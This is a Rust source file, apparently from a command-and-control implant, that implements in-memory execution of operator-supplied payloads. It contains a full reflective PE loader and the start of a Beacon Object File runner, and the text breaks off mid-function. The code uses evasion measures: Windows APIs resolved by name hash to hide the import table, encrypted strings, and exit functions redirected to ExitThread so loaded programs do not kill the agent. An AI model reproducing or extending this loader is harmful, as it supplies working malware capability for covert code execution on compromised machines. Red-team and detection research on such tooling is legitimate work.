// src/agent/inmem.rs
//
// In-memory code execution primitives:
// 1. PE Loader - manually map a PE/DLL into the current process and call its entry point
// 2. BOF Runner - parse a COFF object, resolve relocations, execute a target function
// 3. .NET Host - load the CLR and execute a .NET assembly via COM interop
//
// All three run inside the agent process; no child process is spawned.
//
// the Windows implementations are compiled only with the
// dep-injection feature. Everywhere else (non-Windows targets, and Windows
// skeleton builds) the same modules compile to stubs: DEP_MISSING on
// Windows-without-the-feature, "Windows-only" elsewhere.


// ────────────────────────────────────────────────────────────────────────
// 1. PE LOADER (Windows only)
// ────────────────────────────────────────────────────────────────────────

use crate::strcrypt_rt;
use strcrypt::aes_str;

/// HRESULT severity convention: a negative value is a failure, zero or
/// positive (e.g. S_FALSE = 1) is not. The CLRCreateInstance wrapper
/// returns -1 when the export cannot be resolved, so the zero-path flows
/// into the same error reporting as a real COM failure. Pure and
/// cross-platform so the convention pins in host unit tests.
#[allow(dead_code)] // used from cfg(windows) code and tests
fn hresult_failed(hr: i32) -> bool {
    hr < 0
}
#[cfg(all(target_os = "windows", feature = "dep-injection"))]
pub mod pe_loader {
    use super::*;
    use std::ffi::c_void;
    use std::ptr;
    use std::mem;

    // Minimal PE structure definitions (only what we need for manual mapping)
    #[repr(C)]
    struct ImageDosHeader { e_magic: u16, _pad: [u8; 58], e_lfanew: i32 }

    #[repr(C)]
    struct ImageNtHeaders64 {
        signature: u32,
        file_header: ImageFileHeader,
        optional_header: ImageOptionalHeader64,
    }

    #[repr(C)]
    struct ImageFileHeader {
        machine: u16,
        number_of_sections: u16,
        _time_date_stamp: u32,
        _pointer_to_symbol_table: u32,
        _number_of_symbols: u32,
        size_of_optional_header: u16,
        characteristics: u16,
    }

    #[repr(C)]
    struct ImageOptionalHeader64 {
        magic: u16,
        _pad1: [u8; 14],
        address_of_entry_point: u32,
        _pad2: [u8; 8],
        image_base: u64,
        section_alignment: u32,
        file_alignment: u32,
        _pad3: [u8; 16],
        size_of_image: u32,
        size_of_headers: u32,
        _pad4: [u8; 4],
        _subsystem: u16,
        _dll_characteristics: u16,
        _pad5: [u8; 40],
        number_of_rva_and_sizes: u32,
    }

    #[repr(C)]
    struct ImageSectionHeader {
        name: [u8; 8],
        virtual_size: u32,
        virtual_address: u32,
        size_of_raw_data: u32,
        pointer_to_raw_data: u32,
        _pad: [u8; 12],
        characteristics: u32,
    }

    #[repr(C)]
    struct ImageDataDirectory { virtual_address: u32, size: u32 }

    #[repr(C)]
    struct ImageBaseRelocation { virtual_address: u32, size_of_block: u32 }

    #[repr(C)]
    struct ImageImportDescriptor {
        original_first_thunk: u32,
        _time_date_stamp: u32,
        _forwarder_chain: u32,
        name: u32,
        first_thunk: u32,
    }

    // WinAPI imports
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn VirtualAlloc(addr: *mut c_void, size: usize, alloc_type: u32, protect: u32) -> *mut c_void {
        type F = unsafe extern "system" fn(*mut c_void, usize, u32, u32) -> *mut c_void;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"VirtualAlloc")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(addr, size, alloc_type, protect) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn VirtualProtect(addr: *mut c_void, size: usize, new_protect: u32, old_protect: *mut u32) -> i32 {
        type F = unsafe extern "system" fn(*mut c_void, usize, u32, *mut u32) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"VirtualProtect")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(addr, size, new_protect, old_protect) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn VirtualFree(addr: *mut c_void, size: usize, free_type: u32) -> i32 {
        type F = unsafe extern "system" fn(*mut c_void, usize, u32) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"VirtualFree")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(addr, size, free_type) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn LoadLibraryA(name: *const i8) -> *mut c_void {
        type F = unsafe extern "system" fn(*const i8) -> *mut c_void;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"LoadLibraryA")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(name) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn GetProcAddress(module: *mut c_void, name: *const i8) -> *mut c_void {
        type F = unsafe extern "system" fn(*mut c_void, *const i8) -> *mut c_void;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GetProcAddress")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(module, name) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn FlushInstructionCache(process: *mut c_void, addr: *const c_void, size: usize) -> i32 {
        type F = unsafe extern "system" fn(*mut c_void, *const c_void, usize) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"FlushInstructionCache")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(process, addr, size) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn GetCurrentProcess() -> *mut c_void {
        type F = unsafe extern "system" fn() -> *mut c_void;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GetCurrentProcess")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f() }
    }

    // MEM_* / PAGE_* / IMAGE_NT_SIGNATURE / IMAGE_DIRECTORY_ENTRY_IMPORT are
    // read from config().ffi_windows at runtime (values mirror winnt.h).
    // PE-format values with no typed-config mirror stay const - OS-fixed.
    const IMAGE_DIRECTORY_ENTRY_BASERELOC: usize = 5; // OS-fixed (PE/COFF spec)

    /// Returns `true` when `[offset, offset + len)` lies fully inside `limit`.
    ///
    /// Every offset/RVA below comes from tasking-supplied PE bytes and must be
    /// validated against the source buffer (`pe_bytes.len()`) for reads from
    /// the file, and against `image_size` for reads/writes in the mapped image.
    /// All arithmetic is checked so a hostile value can't wrap the comparison.
    #[inline]
    fn range_ok(offset: usize, len: usize, limit: usize) -> bool {
        offset.checked_add(len).map_or(false, |end| end <= limit)
    }

    /// Bounded C-string read from the mapped image. Scans for the NUL
    /// terminator within `image_size` so a malformed RVA can't send
    /// `CStr::from_ptr` on an unbounded out-of-bounds scan.
    unsafe fn cstr_in_image<'a>(
        base: *const u8,
        image_size: usize,
        rva: usize,
    ) -> Option<&'a std::ffi::CStr> {
        if rva >= image_size {
            return None;
        }
        let bytes = std::slice::from_raw_parts(base.add(rva), image_size - rva);
        let nul = bytes.iter().position(|&b| b == 0)?;
        Some(std::ffi::CStr::from_bytes_with_nul_unchecked(&bytes[..=nul]))
    }

    /// Manually map a PE (EXE or DLL) into memory and call its entry point.
    /// For DLLs this calls DllMain(DLL_PROCESS_ATTACH). For EXEs it calls
    /// the entry point on a new thread and returns immediately.
    ///
    /// Returns Ok(base_address) on success.
    pub unsafe fn load_pe(pe_bytes: &[u8]) -> Result<String, String> {
        // Win32 allocation/protection flags and PE constants mirrored by the
        // typed FFI config (defaults match winnt.h). Fetched once per call.
        let ffi = &crate::config::config().ffi_windows;
        let dir_entry_import = ffi.image_directory_entry_import as usize;

        if pe_bytes.len() < mem::size_of::<ImageDosHeader>() {
            return Err(aes_str!("PE too small"));
        }

        let dos = &*(pe_bytes.as_ptr() as *const ImageDosHeader);
        if dos.e_magic != 0x5A4D { return Err(aes_str!("Invalid DOS signature")); }

        // e_lfanew is a signed i32: a negative value sign-extends to a huge
        // usize, the old `nt_offset + size > len` check wrapped around, and the
        // NT-header deref went out of bounds. Reject negatives outright and do
        // the end-of-header computation with checked arithmetic.
        if dos.e_lfanew < 0 { return Err(aes_str!("Invalid NT header offset (negative e_lfanew)")); }
        let nt_offset = dos.e_lfanew as usize;
        if !range_ok(nt_offset, mem::size_of::<ImageNtHeaders64>(), pe_bytes.len()) {
            return Err(aes_str!("Invalid NT header offset"));
        }
        let nt = &*(pe_bytes.as_ptr().add(nt_offset) as *const ImageNtHeaders64);
        if nt.signature != ffi.image_nt_signature { return Err(aes_str!("Invalid PE signature")); }
        if nt.optional_header.magic != 0x20B { return Err(aes_str!("Only PE32+ (x64) supported")); }

        let image_size = nt.optional_header.size_of_image as usize;
        let header_size = nt.optional_header.size_of_headers as usize;
        let preferred_base = nt.optional_header.image_base;

        // The headers are part of the image, so a PE whose SizeOfHeaders exceeds
        // SizeOfImage is malformed - the header copy would otherwise write past
        // the VirtualAlloc'd region.
        if image_size == 0 || header_size > image_size {
            return Err(aes_str!("Invalid SizeOfImage/SizeOfHeaders"));
        }

        // Section headers live right after the optional header. Validate the
        // ENTIRE table against the file size once, up front, so every
        // per-section read below (the copy loop AND the protection loop) is
        // guaranteed in bounds. Uses checked arithmetic throughout.
        let section_count = nt.file_header.number_of_sections as usize;
        let sections_offset = nt_offset
            .checked_add(4 + mem::size_of::<ImageFileHeader>() + nt.file_header.size_of_optional_header as usize)
            .ok_or_else(|| aes_str!("Invalid section table offset"))?;
        // number_of_sections is a u16, so the multiply cannot overflow usize.
        if !range_ok(sections_offset, section_count * mem::size_of::<ImageSectionHeader>(), pe_bytes.len()) {
            return Err(aes_str!("Section table outside of PE buffer"));
        }

        // 1. Allocate memory for the image
        let base = VirtualAlloc(
            preferred_base as *mut c_void,
            image_size,
            ffi.mem_commit | ffi.mem_reserve,
            ffi.page_readwrite,
        );
        let base = if base.is_null() {
            // Preferred base unavailable; let OS choose
            VirtualAlloc(ptr::null_mut(), image_size, ffi.mem_commit | ffi.mem_reserve, ffi.page_readwrite)
        } else { base };

        if base.is_null() { return Err(aes_str!("VirtualAlloc failed")); }

        // 2. Copy headers - capped by BOTH the file size and the allocated
        // image size (SizeOfHeaders > SizeOfImage is rejected above; the clamp
        // stays as defense-in-depth).
        ptr::copy_nonoverlapping(
            pe_bytes.as_ptr(),
            base as *mut u8,
            header_size.min(pe_bytes.len()).min(image_size),
        );

        // 3. Copy sections (section-table reads are in bounds - validated above)
        for i in 0..section_count {
            let sec = &*(pe_bytes.as_ptr().add(sections_offset + i * mem::size_of::<ImageSectionHeader>()) as *const ImageSectionHeader);
            if sec.size_of_raw_data == 0 { continue; }
            let src_offset = sec.pointer_to_raw_data as usize;
            let dst_offset = sec.virtual_address as usize;
            let copy_size = (sec.size_of_raw_data as usize).min(pe_bytes.len().saturating_sub(src_offset));
            // Validate BOTH source and destination bounds to prevent heap overflow
            // from malformed PE sections specifying out-of-range virtual addresses
            if src_offset + copy_size <= pe_bytes.len()
                && range_ok(dst_offset, copy_size, image_size)
            {
                ptr::copy_nonoverlapping(
                    pe_bytes.as_ptr().add(src_offset),
                    (base as *mut u8).add(dst_offset),
                    copy_size,
                );
            }
        }

        // 4. Process base relocations
        let delta = (base as u64).wrapping_sub(preferred_base) as i64;
        if delta != 0
            && nt.optional_header.number_of_rva_and_sizes > IMAGE_DIRECTORY_ENTRY_BASERELOC as u32
        {
            let data_dir_offset = nt_offset
                + 4 + mem::size_of::<ImageFileHeader>()
                + 112; // offset to DataDirectory in OptionalHeader64

            // Bounds check: verify the data directory entry for relocations
            // is within the PE buffer. Malformed/compacted PEs with a smaller
            // optional header would cause OOB reads without this.
            let reloc_entry_offset = data_dir_offset + IMAGE_DIRECTORY_ENTRY_BASERELOC * 8;
            if range_ok(reloc_entry_offset, 8, pe_bytes.len()) {
                let reloc_dir = &*(pe_bytes.as_ptr().add(reloc_entry_offset) as *const ImageDataDirectory);

                if reloc_dir.virtual_address != 0 && reloc_dir.size != 0 {
                    let reloc_rva = reloc_dir.virtual_address as usize;
                    let reloc_size = reloc_dir.size as usize;
                    let mut offset = 0usize;

                    while offset < reloc_size {
                        // reloc_rva/reloc_size are u32-sized, so this sum cannot
                        // overflow usize; every access below is checked against
                        // image_size before touching the mapped image.
                        let block_rva = reloc_rva + offset;

                        // Block header (8 bytes) must be readable from the image.
                        if !range_ok(block_rva, mem::size_of::<ImageBaseRelocation>(), image_size) {
                            VirtualFree(base, 0, ffi.mem_release);
                            return Err(aes_str!("Relocation block outside mapped image"));
                        }
                        let block = &*((base as *const u8).add(block_rva) as *const ImageBaseRelocation);
                        if block.size_of_block == 0 { break; }
                        let block_size = block.size_of_block as usize;

                        // size_of_block < 8 would underflow `(block_size - 8) / 2`
                        // into a huge entry count (OOB read/write). The whole
                        // block must also fit inside the mapped image.
                        if block_size < 8 || !range_ok(block_rva, block_size, image_size) {
                            VirtualFree(base, 0, ffi.mem_release);
                            return Err(aes_str!("Malformed relocation block size"));
                        }

                        let entry_count = (block_size - 8) / 2;
                        // Entries occupy [block_rva + 8, block_rva + 8 + entry_count*2),
                        // which is inside [block_rva, block_rva + block_size) -
                        // already validated against image_size above.
                        let entries = std::slice::from_raw_parts(
                            (base as *const u8).add(block_rva + 8) as *const u16,
                            entry_count,
                        );
                        for &entry in entries {
                            let reloc_type = entry >> 12;
                            let reloc_offset = (entry & 0x0FFF) as u32;
                            if reloc_type == 10 { // IMAGE_REL_BASED_DIR64
                                let patch_rva = block.virtual_address as usize + reloc_offset as usize;
                                // The patched u64 must lie fully within the image;
                                // the old code wrote through this pointer unchecked.
                                if !range_ok(patch_rva, 8, image_size) {
                                    VirtualFree(base, 0, ffi.mem_release);
                                    return Err(aes_str!("Relocation target outside mapped image"));
                                }
                                let patch_addr = (base as *mut u8).add(patch_rva) as *mut u64;
                                *patch_addr = (*patch_addr as i64 + delta) as u64;
                            }
                        }
                        // block_size >= 8 (checked above) so the walk always advances.
                        offset += block_size;
                    }
                }
            }
        }

        // 5. Resolve imports
        if nt.optional_header.number_of_rva_and_sizes > dir_entry_import as u32 {
            let data_dir_offset = nt_offset + 4 + mem::size_of::<ImageFileHeader>() + 112;
            let import_entry_offset = data_dir_offset + dir_entry_import * 8;
            // Bounds check: verify the import data directory entry is within the PE buffer.
            if range_ok(import_entry_offset, 8, pe_bytes.len()) {
                let import_dir = &*(pe_bytes.as_ptr().add(import_entry_offset) as *const ImageDataDirectory);

                if import_dir.virtual_address != 0 {
                    let import_rva = import_dir.virtual_address as usize;
                    let mut desc_offset = 0usize;
                    loop {
                        // The descriptor walk previously had NO bounds check -
                        // every descriptor read is now validated against the
                        // mapped image before it happens.
                        let desc_rva = import_rva + desc_offset;
                        if !range_ok(desc_rva, mem::size_of::<ImageImportDescriptor>(), image_size) {
                            VirtualFree(base, 0, ffi.mem_release);
                            return Err(aes_str!("Import descriptor outside mapped image"));
                        }
                        let desc = &*((base as *const u8).add(desc_rva) as *const ImageImportDescriptor);
                        if desc.name == 0 { break; }

                        let dll_name = match cstr_in_image(base as *const u8, image_size, desc.name as usize) {
                            Some(s) => s,
                            None => {
                                VirtualFree(base, 0, ffi.mem_release);
                                return Err(aes_str!("Import DLL name outside mapped image"));
                            }
                        };
                        let h_module = LoadLibraryA(dll_name.as_ptr());
                        if h_module.is_null() {
                            let name_str = dll_name.to_string_lossy();
                            VirtualFree(base, 0, ffi.mem_release);
                            return Err(format!("{}: {}", aes_str!("Failed to load dependency"), name_str));
                        }

                        let mut thunk_offset = 0usize;
                        let olt_rva = (if desc.original_first_thunk != 0 { desc.original_first_thunk } else { desc.first_thunk }) as usize;
                        loop {
                            // Each 8-byte thunk read is bounds-checked against
                            // the mapped image (previously unchecked).
                            let olt_entry_rva = olt_rva + thunk_offset;
                            if !range_ok(olt_entry_rva, 8, image_size) {
                                VirtualFree(base, 0, ffi.mem_release);
                                return Err(aes_str!("Import thunk outside mapped image"));
                            }
                            let olt_entry = *((base as *const u8).add(olt_entry_rva) as *const u64);
                            if olt_entry == 0 { break; }

                            let func_addr = if olt_entry & (1u64 << 63) != 0 {
                                // Import by ordinal
                                let ordinal = (olt_entry & 0xFFFF) as u16;
                                GetProcAddress(h_module, ordinal as usize as *const i8)
                            } else {
                                // Import by name (skip 2-byte hint) - bounded C-string
                                // read so a hostile RVA can't scan out of bounds.
                                let name_rva = match (olt_entry as usize).checked_add(2) {
                                    Some(r) => r,
                                    None => {
                                        VirtualFree(base, 0, ffi.mem_release);
                                        return Err(aes_str!("Import name RVA overflow"));
                                    }
                                };
                                let func_name = match cstr_in_image(base as *const u8, image_size, name_rva) {
                                    Some(s) => s,
                                    None => {
                                        VirtualFree(base, 0, ffi.mem_release);
                                        return Err(aes_str!("Import name outside mapped image"));
                                    }
                                };
                                let resolved = GetProcAddress(h_module, func_name.as_ptr());

                                // OPSEC: Redirect process-terminating functions -> ExitThread
                                // so EXEs running in the loader thread don't kill the agent.
                                //
                                // ExitProcess (kernel32) is the obvious one, but MSVC/UCRT
                                // programs compiled with the C runtime usually exit via
                                // exit(), _exit(), _cexit(), _c_exit(), or abort() from
                                // msvcrt.dll / ucrtbase.dll. These call ExitProcess internally,
                                // but the IAT hook on ExitProcess only catches calls through
                                // the loaded PE's own import table - not calls from within
                                // the CRT DLL. We must hook the CRT functions themselves.
                                let fname_bytes = func_name.to_bytes();
                                let is_exit_func = fname_bytes == aes_str!("ExitProcess").as_bytes()
                                    || fname_bytes == aes_str!("exit").as_bytes()
                                    || fname_bytes == aes_str!("_exit").as_bytes()
                                    || fname_bytes == aes_str!("_cexit").as_bytes()
                                    || fname_bytes == aes_str!("_c_exit").as_bytes()
                                    || fname_bytes == aes_str!("abort").as_bytes();

                                if is_exit_func {
                                    let k32_name = std::ffi::CString::new(aes_str!("kernel32.dll")).unwrap();
                                    let et_name = std::ffi::CString::new(aes_str!("ExitThread")).unwrap();
                                    let k32 = LoadLibraryA(k32_name.as_ptr());
                                    let exit_thread = GetProcAddress(k32, et_name.as_ptr());
                                    if !exit_thread.is_null() { exit_thread } else { resolved }
                                } else {
                                    resolved
                                }
                            };

                            // Guard: if GetProcAddress returned NULL, the function doesn't
                            // exist in this DLL version. Writing NULL to the IAT would cause
                            // a null-pointer dereference crash when the PE calls that API.
                            if func_addr.is_null() {
                                let name_info = if olt_entry & (1u64 << 63) != 0 {
                                    format!("{} {}", aes_str!("ordinal"), olt_entry & 0xFFFF)
                                } else {
                                    match (olt_entry as usize).checked_add(2) {
                                        Some(r) => match cstr_in_image(base as *const u8, image_size, r) {
                                            Some(s) => s.to_string_lossy().into_owned(),
                                            None => aes_str!("<invalid name RVA>"),
                                        },
                                        None => aes_str!("<invalid name RVA>"),
                                    }
                                };
                                let dll_str = dll_name.to_string_lossy();
                                VirtualFree(base, 0, ffi.mem_release);
                                return Err(format!("{}: {}!{}", aes_str!("Import resolution failed"), dll_str, name_info));
                            }

                            // Patch the IAT - the write target is validated
                            // against image_size first (previously unchecked).
                            let iat_rva = desc.first_thunk as usize + thunk_offset;
                            if !range_ok(iat_rva, 8, image_size) {
                                VirtualFree(base, 0, ffi.mem_release);
                                return Err(aes_str!("IAT entry outside mapped image"));
                            }
                            let iat_slot = (base as *mut u8).add(iat_rva) as *mut u64;
                            *iat_slot = func_addr as u64;

                            thunk_offset += 8;
                        }

                        desc_offset += mem::size_of::<ImageImportDescriptor>();
                    }
                }
            }
        }

        // 6. Set section protections (table reads are in bounds - validated
        // above; each protection range is clamped to the mapped image so a
        // malformed section header can't make VirtualProtect touch memory
        // past the allocation).
        for i in 0..section_count {
            let sec = &*(pe_bytes.as_ptr().add(sections_offset + i * mem::size_of::<ImageSectionHeader>()) as *const ImageSectionHeader);
            let raw_protect_size = if sec.virtual_size > 0 { sec.virtual_size } else { sec.size_of_raw_data } as usize;
            if raw_protect_size == 0 { continue; }
            let va = sec.virtual_address as usize;
            if va >= image_size { continue; }
            let size = raw_protect_size.min(image_size - va);

            let is_exec = sec.characteristics & 0x20000000 != 0;  // IMAGE_SCN_MEM_EXECUTE
            let is_write = sec.characteristics & 0x80000000 != 0; // IMAGE_SCN_MEM_WRITE

            let protect = match (is_exec, is_write) {
                (true, true) => ffi.page_execute_readwrite,
                (true, false) => ffi.page_execute_read,
                (false, true) => ffi.page_readwrite,
                (false, false) => 0x02, // PAGE_READONLY - OS-fixed, not mirrored
            };

            let mut old = 0u32;
            VirtualProtect(
                (base as *mut u8).add(va) as *mut c_void,
                size,
                protect,
                &mut old,
            );
        }

        FlushInstructionCache(GetCurrentProcess(), base, image_size);

        // 7. Call entry point
        let entry_rva = nt.optional_header.address_of_entry_point as usize;
        if entry_rva == 0 {
            return Ok(format!("{} 0x{:X} {}", aes_str!("PE mapped at"), base as usize, aes_str!("(no entry point)")));
        }
        // A hostile AddressOfEntryPoint would otherwise make us call memory
        // outside the mapped image.
        if entry_rva >= image_size {
            VirtualFree(base, 0, ffi.mem_release);
            return Err(aes_str!("Entry point outside mapped image"));
        }

        let is_dll = nt.file_header.characteristics & 0x2000 != 0; // IMAGE_FILE_DLL
        let entry_addr = (base as *const u8).add(entry_rva);

        if is_dll {
            // DllMain(hinstDLL, DLL_PROCESS_ATTACH, NULL)
            type DllMain = unsafe extern "system" fn(*mut c_void, u32, *mut c_void) -> i32;
            let dll_main: DllMain = mem::transmute(entry_addr);
            let result = dll_main(base, 1, ptr::null_mut());
            Ok(format!("{} 0x{:X}, {} {}", aes_str!("DLL loaded at"), base as usize, aes_str!("DllMain returned"), result))
        } else {
            // EXE: run entry on a new thread.
            // Process-terminating functions (ExitProcess, exit, _exit, abort, etc.)
            // are redirected to ExitThread in the IAT above so the loaded EXE only
            // terminates its own thread rather than the entire agent process.
            let base_copy = base as usize;
            let entry_copy = entry_addr as usize;
            let image_size = nt.optional_header.size_of_image as usize;

            // Spawn the EXE runner, then a cleanup thread that waits for it to
            // finish and frees the mapped image. Without this, every in-memory EXE
            // permanently leaks its VirtualAlloc'd image, eventually OOM'ing the agent.
            let exe_thread = std::thread::spawn(move || {
                type EntryPoint = unsafe extern "system" fn() -> u32;
                let ep: EntryPoint = mem::transmute(entry_copy);
                ep();
            });

            std::thread::spawn(move || {
                // join() returns Err if the thread panicked or was killed (ExitThread),
                // but in both cases the thread has terminated and its memory is safe to free.
                let _ = exe_thread.join();
                /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
                unsafe fn VirtualFree(addr: *mut c_void, size: usize, free_type: u32) -> i32 {
                    type F = unsafe extern "system" fn(*mut c_void, usize, u32) -> i32;
                    static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
                    let p = *P.get_or_init(||
                        crate::agent::injection::win_resolve::resolve_ptr(
                            b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"VirtualFree")));
                    // resolve_ptr returns 0 when the export (or its forwarder chain)
                    // cannot be resolved - never transmute+call that (instant AV).
                    if p == 0 { return 0; }

                    let f: F = unsafe { std::mem::transmute(p) };
                    unsafe { f(addr, size, free_type) }
                }
                unsafe {
                    VirtualFree(base_copy as *mut c_void, 0,
                        crate::config::config().ffi_windows.mem_release);
                }
            });

            Ok(format!("{} 0x{:X} ({}KB), {}", aes_str!("EXE mapped at"), base_copy, image_size / 1024, aes_str!("entry thread spawned")))
        }
    }
}

// Stub for non-Windows and for Windows skeleton builds .
#[cfg(not(all(target_os = "windows", feature = "dep-injection")))]
pub mod pe_loader {
    #[allow(unused_imports)]
    use super::{aes_str, strcrypt_rt};

    pub unsafe fn load_pe(_pe_bytes: &[u8]) -> Result<String, String> {
        #[cfg(target_os = "windows")]
        return Err(crate::agent::scripting::depstub::dep_missing_error(
            crate::agent::scripting::depstub::DEP_INJECTIONPACK,
            "inmem:pe",
        ));
        #[cfg(not(target_os = "windows"))]
        Err(aes_str!("PE loading is Windows-only"))
    }
}

// ────────────────────────────────────────────────────────────────────────
// 2. BOF RUNNER (Beacon Object File - COFF loader)
// ────────────────────────────────────────────────────────────────────────

#[cfg(all(target_os = "windows", feature = "dep-injection"))]
pub mod bof {
    use std::ffi::c_void;
    use std::ptr;
    use std::mem;
    use std::collections::{HashMap, HashSet};
    use std::sync::{Mutex, OnceLock};
    use super::{aes_str, strcrypt_rt};

    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn VirtualAlloc(addr: *mut c_void, size: usize, alloc_type: u32, protect: u32) -> *mut c_void {
        type F = unsafe extern "system" fn(*mut c_void, usize, u32, u32) -> *mut c_void;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"VirtualAlloc")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(addr, size, alloc_type, protect) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn VirtualFree(addr: *mut c_void, size: usize, free_type: u32) -> i32 {
        type F = unsafe extern "system" fn(*mut c_void, usize, u32) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"VirtualFree")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(addr, size, free_type) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn LoadLibraryA(name: *const i8) -> *mut c_void {
        type F = unsafe extern "system" fn(*const i8) -> *mut c_void;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"LoadLibraryA")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(name) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn GetProcAddress(module: *mut c_void, name: *const i8) -> *mut c_void {
        type F = unsafe extern "system" fn(*mut c_void, *const i8) -> *mut c_void;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GetProcAddress")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(module, name) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn GetModuleHandleA(name: *const i8) -> *mut c_void {
        type F = unsafe extern "system" fn(*const i8) -> *mut c_void;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GetModuleHandleA")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(name) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn FlushInstructionCache(process: *mut c_void, addr: *const c_void, size: usize) -> i32 {
        type F = unsafe extern "system" fn(*mut c_void, *const c_void, usize) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
